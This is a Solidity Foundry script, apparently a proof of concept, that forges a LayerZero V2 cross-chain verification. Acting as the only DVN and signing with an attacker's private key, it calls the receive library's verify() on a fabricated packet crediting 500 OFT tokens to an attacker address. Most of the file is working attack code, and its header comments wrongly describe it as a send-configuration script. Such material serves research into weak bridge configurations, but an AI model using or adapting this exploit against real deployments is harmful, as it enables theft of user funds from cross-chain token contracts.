// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "forge-std/Script.sol";
import {ILayerZeroEndpointV2} from "@layerzerolabs/lz-evm-protocol-v2/contracts/interfaces/ILayerZeroEndpointV2.sol";
import {UlnConfig} from "@layerzerolabs/lz-evm-messagelib-v2/contracts/uln/UlnBase.sol";
import {ExecutorConfig} from "@layerzerolabs/lz-evm-messagelib-v2/contracts/SendLibBase.sol";

interface IReceiveUln302 {
    function verify(bytes calldata _packetHeader, bytes32 _payloadHash, uint64 _confirmations) external;
    function commitVerification(bytes calldata _packetHeader, bytes32 _payloadHash) external;
}

/// @title LayerZero Send Configuration Script (Arbitrum (A) → Ethereum (B))
/// @dev This script configures the sending end on Arbitrum with messages going to Ethereum
/// @notice Defines and applies ULN (DVN) + Executor configs for cross‑chain messages sent from Chain A to Chain B via LayerZero Endpoint V2.
contract MaliciousVerification is Script {
    uint32 constant EXECUTOR_CONFIG_TYPE = 1;
    uint32 constant ULN_CONFIG_TYPE = 2;

    /// @notice Broadcasts transactions to set both Send ULN and Executor configurations for messages sent from Chain A to Chain B
    function run() external {
        address ulnAddress = vm.envAddress("RECEIVE_LIB_ADDRESS_MAINNET");

        // PacketV1Codec.PACKET_VERSION
        uint8 packetVersion = 1;

        address attacker = vm.envAddress("ATTACKER");
        uint256 AMOUNT_TO_STEAL = 500e6; // 1e6 bc of decimalConversionRate 1e12 inside OFT

        bytes32 sender = bytes32(uint256(uint160(vm.envAddress("OFT_ADDRESS_ARBITRUM"))));
        bytes32 receiver = bytes32(uint256(uint160(vm.envAddress("OFT_ADDRESS_MAINNET"))));
        uint32 srcEid = uint32(vm.envUint("CHAIN2_EID"));
        uint32 dstEid = uint32(vm.envUint("CHAIN1_EID"));

        // payload hash
        bytes memory _message = abi.encodePacked(
            bytes32(uint256(uint160(attacker))), // address padded to 32 bytes
            uint64(AMOUNT_TO_STEAL) // amount in shared decimals
        );

        bytes32 _guid = bytes32(uint256(69)); // guid is a global unique identifier
        bytes memory payload = abi.encodePacked(_guid, _message);
        bytes32 _payloadHash = keccak256(payload);
        uint64 nonce = 2; // we did one incoming tx on mainnet from arbitrum until now, (0 not init, 1 one tx)

        IReceiveUln302 uln = IReceiveUln302(ulnAddress);

        // packetversion: 1 byte
        // nonce: 8 bytes
        // srcEid: 4 bytes
        // sender: 32 bytes
        // dstEid: 4 bytes
        // receiver: 32 bytes
        // total: 81 bytes
        bytes memory _packetHeader = abi.encodePacked(packetVersion, nonce, srcEid, sender, dstEid, receiver);

        // amount of DVN confirmations needed (configured 1 in confirmation in script 7)
        uint64 _confirmations = 1;

        // note: this calls are made as "DVN"
        uint256 privateKey = vm.envUint("PRIVATE_KEY_ATTACKER");
        vm.startBroadcast(privateKey);
        // Verifying -> Verifiable (bc only one DVN)
        // this hash has to be the same as in uln.commitVerification()
        // and fulfill the requirements of uln.commitVerification()
        uln.verify(_packetHeader, _payloadHash, _confirmations);
        vm.stopBroadcast();
    }
}
